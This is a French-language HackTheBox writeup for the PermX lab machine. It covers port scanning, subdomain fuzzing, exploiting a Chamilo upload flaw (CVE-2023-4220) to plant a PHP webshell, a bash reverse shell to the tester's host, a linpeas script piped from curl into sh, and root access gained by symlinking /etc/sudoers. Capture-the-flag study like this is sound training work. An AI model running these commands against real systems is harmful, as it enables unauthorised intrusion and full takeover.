---
description: >-
  PermX HackTheBox Easy Linux machine writeup covering Subdomain enumeration, Chamilo exploitation, LINpeas enumeration system, and Sudoers escalation privilege (permissions changed /etc/sudoers file), with practical commands, foothold analysis, and privilege escalation notes.
icon: linux
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# PermX HackTheBox Writeup
{% embed url="https://app.hackthebox.com/machines/PermX" %}

{% hint style="warning" %}
**Skills:**

* Subdomain Enumeration
* Chamilo Explotation
* LINpeas enumeration system
* Sudoers escalation privilege (permissions changed /etc/sudoers file)
{% endhint %}

## Reconnaissance: <a href="#reconnaissance" id="reconnaissance"></a>

**Création de l'espace de travail :**

Nous établirons notre espace de travail en créant trois dossiers pour stocker les contenus importants, les exploits et les résultats de la reconnaissance à l'aide de Nmap.

<figure><img src="../../../.gitbook/assets/image (2244).png" alt="" width="563"><figcaption></figcaption></figure>

**Vérification de la Connectivité VPN**

Vérification de la connexion VPN pour assurer une communication stable avec la machine cible.

<figure><img src="../../../.gitbook/assets/image (1449).png" alt="" width="563"><figcaption></figcaption></figure>

**Recherche des ports ouverts avec Nmap :**

Exploration des ports ouverts et exportation dans le fichier "allPorts" dans le répertoire Nmap:

```bash
nmap -p- --open -sS --min-rate 5000 -vvv -n -Pn 10.10.11.23 -oG allPorts
```

<figure><img src="../../../.gitbook/assets/image (1450).png" alt="" width="563"><figcaption></figcaption></figure>

**Analyse des ports ouverts avec extractPorts:**

Utilisation de la fonction extractPorts pour afficher de manière synthétique les ports ouverts et les copier dans le clipboard.

<figure><img src="../../../.gitbook/assets/image (1451).png" alt="" width="563"><figcaption></figcaption></figure>

**Scan de la version des ports avec Nmap:**

Utilisation de Nmap pour scanner la version des ports et extraction des informations dans le fichier "targeted" :

```bash
nmap -sCV -p80,22 10.10.11.23 -oN targeted
```

<figure><img src="../../../.gitbook/assets/image (1452).png" alt="" width="563"><figcaption></figcaption></figure>

Pour résoudre les noms de domaine en adresses IP via DNS, on insère dans le fichier `/etc/hosts` le nom de domaine associé à son adresse IP

<figure><img src="../../../.gitbook/assets/image (1453).png" alt="" width="563"><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (1454).png" alt=""><figcaption></figcaption></figure>

**Recherche de répertoires possibles avec Gobuster :**

Utilisation de Gobuster pour scanner les répertoires possibles sur le site Web avec le fichier de liste de répertoires Medium.

```bash
gobuster dir -u http://permx.htb/ -w /usr/share/SecLists/Discovery/Web-Content/directory-list-2.3-medium.txt -t 20
```

<figure><img src="../../../.gitbook/assets/image (1455).png" alt=""><figcaption></figcaption></figure>

**Recherche de répertoires avec Gobuster:**

Utilisez **Gobuster** avec une dictionnaire pour trouver des fichiers d'accès cachés.

```bash
gobuster dir -u http://permx.htb -w /usr/share/SecLists/Discovery/Web-Content/directory-list-2.3-medium.txt -t 20 -x php,html,bk
```

<figure><img src="../../../.gitbook/assets/image (1456).png" alt=""><figcaption></figcaption></figure>

### Énumération des [sous-domaine](permx-hackthebox-writeup.md#enumeration-de-sous-domaine)

Pour énumérer les sous-domaines d'un site web à l'aide de l'outil Wfuzz via la console, vous pouvez utiliser la commande suivante :

{% code fullWidth="true" %}
```bash
wfuzz -c --hc=404,302,400 -t 20 -w /usr/share/SecLists/Discovery/DNS/subdomains-top1million-5000.txt -H "Host: FUZZ.permx.htb" http://permx.htb
```
{% endcode %}

<figure><img src="../../../.gitbook/assets/image (1457).png" alt=""><figcaption></figcaption></figure>

Assurez-vous de mettre à jour le fichier `/etc/hosts` pour inclure les sous-domaines découverts :

<figure><img src="../../../.gitbook/assets/image (1458).png" alt="" width="563"><figcaption></figcaption></figure>

{% embed url="http://lms.permx.htb/" %}

<figure><img src="../../../.gitbook/assets/image (1459).png" alt=""><figcaption></figcaption></figure>

## Vulnerability Chamilo (gestionnaire de contenu):

Chamilo présente une vulnérabilité, identifiée sous CVE-2023-4220, permettant l'exécution de code à distance (RCE). Pour exploiter cette faille, vous pouvez utiliser le script suivant disponible sur GitHub :

{% embed url="https://github.com/m3m0o/chamilo-lms-unauthenticated-big-upload-rce-poc" %}

#### Clonez le dépôt GitHub :

```bash
git clone https://github.com/m3m0o/chamilo-lms-unauthenticated-big-upload-rce-poc
cd chamilo-lms-unauthenticated-big-upload-rce-poc
```

2. Effectuez une vérification pour voir si la vulnérabilité est présente sur la cible :

```bash
python3 main.py -u http://example.com/chamilo -a scan
```

<figure><img src="../../../.gitbook/assets/image (1460).png" alt=""><figcaption></figcaption></figure>

### Webshell:

Si la vulnérabilité est présente, injectez un **webshell PHP** dans Chamilo :

```bash
python3 main.py -u http://lms.permx.htb/ -a webshell
```

<figure><img src="../../../.gitbook/assets/image (1462).png" alt=""><figcaption></figcaption></figure>

Une fois le webshell injecté, vous pourrez exécuter des commandes sur la machine cible.

<figure><img src="../../../.gitbook/assets/image (1447).png" alt=""><figcaption></figcaption></figure>

### Reverse Shell:

Pour établir une connexion reverse shell et obtenir un accès à la machine, exécutez la commande suivante depuis votre terminal :

```url
bash -c "bash -i >%26 /dev/tcp/10.10.14.46/4444 0>%261"
```

Ensuite, mettez-vous en écoute sur le port 4444 :

```bash
nc -nlvp 4444
```

<figure><img src="../../../.gitbook/assets/image (1448).png" alt="" width="563"><figcaption></figcaption></figure>

## Privilege Escalation: <a href="#elevation-de-privileges" id="elevation-de-privileges"></a>

**Énumération du Système (**[**LINpeas**](https://github.com/carlospolop/PEASS-ng/tree/master/linPEAS)**):**

Nous utilisons Linpeas pour la reconnaissance des privilèges:

```bash
curl -L https://github.com/carlospolop/PEASS-ng/releases/latest/download/linpeas.sh | sh
```

<figure><img src="../../../.gitbook/assets/image (1446).png" alt=""><figcaption></figcaption></figure>

**Découverte d'un nouvel utilisateur :**

Pendant l'énumération, nous avons identifié un nouvel utilisateur nommé `mtz`.

<figure><img src="../../../.gitbook/assets/image (1442).png" alt=""><figcaption></figcaption></figure>

**Récupération d'un mot de passe :**

Le mot de passe suivant a été trouvé :

<figure><img src="../../../.gitbook/assets/image (1443).png" alt=""><figcaption></figcaption></figure>

```bash
mtz:03F6lY3uXAP2bkW8
```

<figure><img src="../../../.gitbook/assets/image (1444).png" alt=""><figcaption></figcaption></figure>

#### Flag user.txt:

<figure><img src="../../../.gitbook/assets/image (1445).png" alt=""><figcaption></figcaption></figure>

### Sudoers:

En exécutant la commande `sudo -l`, on découvre que nous avons la possibilité d'exécuter un script en tant que **root**.

```bash
sudo -l
```

<figure><img src="../../../.gitbook/assets/image (2252).png" alt=""><figcaption></figcaption></figure>

Ce script Bash modifie les permissions d'accès d'un utilisateur sur un fichier spécifique en utilisant les ACL, après avoir vérifié la validité du chemin et que la cible est bien un fichier.

<figure><img src="../../../.gitbook/assets/image (2246).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (2247).png" alt=""><figcaption></figcaption></figure>

Finalement, accordons à l'utilisateur mtz les droits de lecture et écriture sur le fichier

```bash
sudo /opt/acl.sh mtz rw /etc/sudoers
```

Une erreur se produit car le fichier doit être situé dans notre répertoire `/home/mtz`

<figure><img src="../../../.gitbook/assets/image (2248).png" alt="" width="535"><figcaption></figcaption></figure>

Pour résoudre une solution de contournement pourrait être de créer un lien symbolique d'un fichier système vers le répertoire `/home/mtz/` et d'exécuter le script sur ce lien.

```bash
ln -s /etc/sudoers /home/mtz/sudoers_link
sudo /opt/acl.sh mtz rw /home/mtz/sudoers_link
```

<figure><img src="../../../.gitbook/assets/image (2249).png" alt=""><figcaption></figcaption></figure>

Nous devons modifier le fichier "sudoers\_link", ce qui mettra à jour le fichier sudoers, pour donner tous les droits à l'utilisateur mtz.

```bash
mtz ALL=(ALL:ALL) ALL
```

<figure><img src="../../../.gitbook/assets/image (2250).png" alt=""><figcaption></figcaption></figure>

### Flag root : ) <a href="#flag-root" id="flag-root"></a>

<figure><img src="../../../.gitbook/assets/image (2251).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (1417).png" alt="" width="563"><figcaption></figcaption></figure>
